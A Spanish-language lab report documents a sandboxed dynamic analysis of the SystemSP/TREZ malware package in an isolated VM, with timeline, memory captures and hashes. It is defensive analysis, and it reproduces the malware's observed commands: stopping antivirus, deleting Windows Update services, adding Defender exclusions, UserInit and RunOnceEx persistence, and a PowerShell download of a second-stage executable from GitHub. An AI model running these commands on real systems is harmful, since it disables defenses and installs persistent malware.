# F23 — Corrida sacrificial controlada de SystemSP original

Fecha: 2026-12-17
Entorno: VM VirtualBox `gminst4ll-analysis`, NIC `intnet`, snapshot limpio `clean-tooled`, infraestructura local del laboratorio.
Clasificación: **evidencia dinámica de laboratorio / no ejecución en víctima real**.

## 1. Objetivo y alcance

El objetivo era evaluar si la cadena TREZ/SystemSP podía observarse con el paquete `SystemSP.rar` original custodiado, sin contacto con infraestructura real, y capturar:

- efectos destructivos/persistentes del payload original;
- telemetría Sysmon ampliada (procesos, red cuando configurada, ficheros y registry);
- memoria de la VM en momentos relevantes;
- comportamiento tras reboot y consumo de persistencia.

No se ejecutó nada en el host. Los dominios implicados fueron redirigidos a `127.0.0.1` dentro del guest y la NIC permaneció en `intnet`.

## 2. Condiciones y modificaciones de laboratorio

La corrida usó `TREZ_cor_systemsp_safe_e3http_dropboxhttp.exe` desde `Z:` porque esa variante ya había demostrado en F22 que podía atravesar E3/Dropbox en laboratorio. Mantiene cambios lab-only preexistentes:

- E3 y Dropbox convertidos a HTTP preservando longitud;
- rama de extracción forzada en el batch embebido;
- sección administrativa del batch embebido neutralizada por la variante base segura.

El cambio respecto a F22 fue servir el **RAR original**:

```text
malware_samples/systemsp/SystemSP.rar
tamaño: 4014 bytes
SHA256: a50e078598a08faa5ec554c36e58cf201f167e5f272b39f5107fffc6c44369f8
```

El reboot destructivo fue cancelado temporalmente con un bucle de `shutdown /a` durante la ventana de captura. Esta fue la única interferencia operativa deliberada sobre la fase destructiva; no se bloquearon los comandos de registry, servicios, tareas, Defender, hosts ni persistencia.

Limitación importante: la variante base seguía teniendo desarmada la sección admin del batch embebido. Por tanto, F23 prueba de forma fuerte los scripts SystemSP originales extraídos, pero no reproduce necesariamente el 100% del comportamiento del TREZ original sin parches.

## 3. Timeline observado

La primera captura de memoria comenzó demasiado pronto y pausó la VM durante la espera de red. Esto desplazó la descarga real varios minutos respecto a `t0`, pero no invalida los eventos posteriores; sí significa que el primer core es una captura temprana de bajo valor.

Timeline útil UTC:

```text
12:42:09  lanzamiento target y bucle temporal shutdown /a
12:42:40  inicio core temprano; la VM quedó pausada durante la captura
12:45:39  GET E3 HTTP -> 200 paste
12:45:39  GET Dropbox/SystemSP.rar -> 200, 4014 bytes, payload original
12:45:44  ejecución de babuchen.bat por wscript/cmd
12:45:45  exclusiones Defender materializadas por MsMpEng
12:45:46-51 comandos destructivos/persistentes
12:45:51  shutdown /r /t 5 /f emitido por babuchen.cmd
12:45:53  reboot cancelado por el control de laboratorio
12:48:53  inicio core post-explotación
12:57:xx  reboot manual para ejercitar persistencia
post-boot UserInit persistió; rodendron.vbs arrancó
post-boot powershell Invoke-WebRequest intentó descargar Windows Compatibility Agent
```

La descarga real registrada por la infraestructura fue:

```text
HTTP-RESP ... SystemSP.rar ... status=200 bytes=4014 label=systemsp-rar
```

## 4. Procesos destructivos observados

Sysmon muestra `cmd.exe` ejecutando:

```text
"C:\ProgramData\SystemSP\SystemSP\babuchen.bat"
```

Desde ese contexto se observaron, entre otros:

```text
reg.exe ADD ... Policies\System /v EnableLUA /t REG_DWORD /d 0 /f
net.exe stop "Panda Security Service"
net.exe stop "MBAMService"
net.exe stop "Avast Antivirus"
net.exe stop "AvgSvc"
net.exe stop "ekrn"
net.exe stop "Norton Security"
net.exe stop "McShield"
net.exe stop "Sophos"
net.exe stop "Trend Micro"
net.exe stop "Zonelabs"
net.exe stop "F-Secure HIPS"
net.exe stop "GData Antivirus"
net.exe stop "DrWeb"
net.exe stop "ClamWin"
reg.exe delete HKLM\SYSTEM\CurrentControlSet\Services\wuauserv /f
reg.exe delete HKLM\SYSTEM\CurrentControlSet\Services\UsoSvc /f
reg.exe delete HKLM\SYSTEM\CurrentControlSet\Services\BITS /f
reg.exe delete HKLM\SYSTEM\CurrentControlSet\Services\WaaSMedicSvc /f
reg.exe add ... WindowsUpdate /v DisableWindowsUpdateAccess /d 1 /f
reg.exe add ... WindowsUpdate\AU /v NoAutoUpdate /d 1 /f
schtasks.exe /Delete /TN "\Microsoft\Windows\WindowsUpdate\Scheduled Start" /F
schtasks.exe /Delete /TN "\Microsoft\Windows\UpdateOrchestrator\*" /F
reagentc.exe /setreimage /path ""
reg.exe add ... RunOnceEx\0001 /v RodendronLoader /d "wscript.exe ...rodendron.vbs" /f
powershell.exe -Command "Set-MpPreference -UILockdown $true"
bcdedit.exe /deletevalue {current} safeboot
shutdown.exe /r /t 5 /f
```

Notas de precisión:

- `EnableLUA=0` ya era baseline del snapshot por tener UAC desactivado; el evento prueba que el malware ejecutó el comando, no que ese valor fuera un cambio neto en esta VM.
- Los servicios AV externos no existían, así que los `net stop` fueron intentos sin efecto material.
- `bcdedit /deletevalue {current} safeboot` elimina safeboot; en esta corrida no se observó que SystemSP lo estableciera.
- La eliminación de `BITS` no produjo eliminación persistente de la clave en el estado final (`BITS-key=True`), mientras que `wuauserv`, `UsoSvc` y `WaaSMedicSvc` sí quedaron ausentes. Debe documentarse como resultado específico de esta VM, no como efecto universal.

## 5. Cambios de estado confirmados antes de reboot

Estado final pre-reboot:

```text
UserInit=C:\Windows\system32\userinit.exe,,wscript.exe "C:\ProgramData\SystemSP\SystemSP\max.vbs"
wuauserv-key=False
UsoSvc-key=False
BITS-key=True
WaaSMedicSvc-key=False
DisableWindowsUpdateAccess=1
NoAutoUpdate=1
UILockdown=True
TXT2 exists=True len=7
archive.rar exists=True len=4014
SystemSP exists=True
Windows Compatibility Agent.exe exists=False
```

Sysmon confirma exclusiones Defender materializadas a las `12:45:45` como eventos de `MsMpEng.exe`:

```text
Exclusions\Paths\C:\Windows\System32\Wscript.exe = 0
Exclusions\Paths\C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe = 0
Exclusions\Paths\C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSbuild.exe = 0
Exclusions\Paths\C:\cvtres.exe = 0
Exclusions\Paths\C:\conhost.exe = 0
Exclusions\Paths\C:\cmd.exe = 0
Exclusions\Paths\C:\ = 0
Exclusions\Processes\appy.exe = 0
Exclusions\Processes\Service Runtime Management Agent.exe = 0
```

Esto es evidencia dinámica directa de debilitamiento de defensas en el guest.

## 6. Persistencia tras reboot manual

Tras copiar evidencia y capturar memoria, se emitió reboot manual. Post-boot se observó:

```text
UserInit=C:\Windows\system32\userinit.exe,,wscript.exe "C:\ProgramData\SystemSP\SystemSP\max.vbs"
TXT2=True
SystemSP=True
```

Además había procesos activos:

```text
wscript.exe "C:\ProgramData\SystemSP\SystemSP\rodendron.vbs" /elevated
powershell.exe -Command "Invoke-WebRequest -Uri 'https://github.com/boycots563/wlt56/raw/main/Windows%20Compatibility%20Agent.exe' -OutFile 'C:\Users\analyst\AppData\Local\Temp\Windows Compatibility Agent.exe'"
```

La clave `RunOnceEx` aparecía ya consumida/vacía tras el arranque, coherente con ejecución de la persistencia. Esto confirma dinámicamente:

- persistencia `UserInit` sobrevive al reboot;
- persistencia `RunOnceEx` es consumida y ejecuta `rodendron.vbs`;
- `rodendron.vbs` intenta descargar la segunda etapa GitHub;
- en esta ventana no existía todavía `%TEMP%\Windows Compatibility Agent.exe`.

El dominio GitHub estaba redirigido a la infraestructura local; no hubo contacto externo.

## 7. Memoria capturada

Se capturaron tres cores VirtualBox:

| archivo | momento | valor |
|---|---|---|
| `f23run1-live.core` | durante espera inicial, antes de la descarga efectiva | bajo; sirve como control del artefacto de pausa; SHA256 `b18056b6946dc912576df4a68d48b79b6c5ebacf8c277d8c962c318c6b9fb478` |
| `f23run1-postexploitation.core` | tras ejecución destructiva, antes del reboot | medio; scripts principales ya habían terminado, conserva estado volátil residual; SHA256 `9a7db45ac15a7b931de15a105f4fb763931d00cd78b3d79290495795a4c72f13` |
| `f23run1-postreboot-rodendron.core` | tras reboot con `rodendron.vbs`/downloader activo | alto; captura persistencia ejecutada y segunda etapa en curso; SHA256 `09603a77dd027586e52a4ce9192ad6d025e04121a413bbe6f8954bad2ac9ff4d` |

La telemetría post-reboot exportada quedó en `f23-postreboot-sysmon.xml` (SHA256 `17c22a8181f8b48a53f0a5517f5866301dec77baad8640b4b28494aa46c5facf`) y la comprobación directa post-reboot en `f23run1-postreboot-check.txt` (SHA256 `da33f0b2c64a13051d4c403fab3639d5b0dc0d0978c9100dda45144fe10af388`). Sysmon no capturó la creación inicial de `rodendron` por arranque tardío del servicio tras reboot, pero la observación directa del proceso vivo y el core de memoria sí la documentan.

La captura del primer core pausó la VM y retrasó la descarga; este efecto queda documentado y no debe interpretarse como comportamiento del implante. El segundo y tercer core son los relevantes para análisis posterior.

## 8. Artefactos y hashes principales

| artefacto | SHA-256 |
|---|---|
| `archive-original-served.rar` | `a50e078598a08faa5ec554c36e58cf201f167e5f272b39f5107fffc6c44369f8` |
| `SystemSP/max.vbs` | `4edbc0f24b9c11875bcbc9dfc628dd47c3f9eea9807750487602d00cdac15707` |
| `SystemSP/babuchen.bat` | `e861568c8c88b45ed8f969e31da8fbf0cc6cc4a8466e255ef21c446178463875` |
| `SystemSP/rodendron.vbs` | `493b1137f016c03f7d0037fa5e190a01aca7dcd05074d36518499b98f706bed4` |
| `SystemSP/WinStatChecking.bat` | `ace44b9955e119a36c6f63ecd6f3f4b5f6f052eeed83bf93fb96b508e9e938f8` |
| `dlldll.bat` | `a1c16782981e973dcc2063df0dc5aba8f3d003cca1e4f2f3b411b0ca0b6b3942` |
| `dlldll.vbs` | `33a4b1806a4f05e0e19633113b0ace5dd4b63f39e8e39e6e2ef18a2c64fadcd0` |
| `TXT2` | `dda2cd6ddfcbac06f0676855a4c3c4a1211393124b5309903f4c0ea7567b13ed` |
| `f23-final-sysmon.xml` | `542b46b9e7a550fd42e9564f92e172ca47ae138711378cd1f93966d6796d996c` |
| `final-state.txt` | `3fee694165a237f419419735f9dd121702616ade24a85cfd3f111a76a054abf9` |
| `e3dbg-f23run1.jsonl` | `fc03a5066822a0527421003ae2892e2c7363f5fd86d8ca7af327f8571e28a691` |
| `infra_hits-after-f23run1.log` | `5184d0abee42111bc6fd768e7c440de8a01c27abbae6ea8c38c29356ac091940` |

Los hashes de los cores de memoria se calculan en `derived/lab/dyn/f23-systemsp/f23run1-sha256-manifest.txt` por su tamaño.

## 9. Limitaciones específicas

1. La corrida no reproduce el TREZ completamente original: la rama de extracción y las URLs seguían modificadas para laboratorio, y la sección admin del batch embebido seguía desarmada.
2. Los scripts SystemSP ejecutados sí eran los originales extraídos del RAR custodiado.
3. El reboot destructivo fue cancelado durante la ventana de captura; posteriormente se ejercitó reboot manual.
4. La primera captura de memoria indujo pausa y desplazó la timeline.
5. La VM carecía de AV de terceros, por lo que los comandos de parada/borrado AV solo prueban intento, no eficacia real contra esos productos.
6. `raw.githubusercontent.com` estaba contenido en laboratorio; no se sabe si el payload de segunda etapa habría ejecutado en producción.
7. El flood de `shutdown /a` generó muchos eventos Sysmon y pudo desplazar eventos tempranos; la cadena E3/staging ya está cubierta por F22, por lo que esto no elimina el valor de F23 para persistencia/destrucción.

## 10. Conclusión

F23 confirma experimentalmente que los scripts SystemSP originales:

- alteran persistencia de logon mediante `UserInit`;
- crean persistencia `RunOnceEx` para `rodendron.vbs`;
- añaden exclusiones Defender amplias;
- activan `UILockdown`;
- intentan detener servicios AV comunes;
- eliminan o intentan eliminar componentes de Windows Update;
- deshabilitan Windows Update por política;
- eliminan tareas de actualización;
- alteran WinRE;
- escriben `TXT2` como marcador de fase;
- ordenan reboot;
- tras reboot ejecutan `rodendron.vbs` y lanzan la descarga de la segunda etapa GitHub.

Estos son hechos observados en VM aislada. No implican que esos efectos ocurrieran en una víctima real, pero elevan sustancialmente la confianza sobre capacidad e intención operativa del paquete SystemSP original.
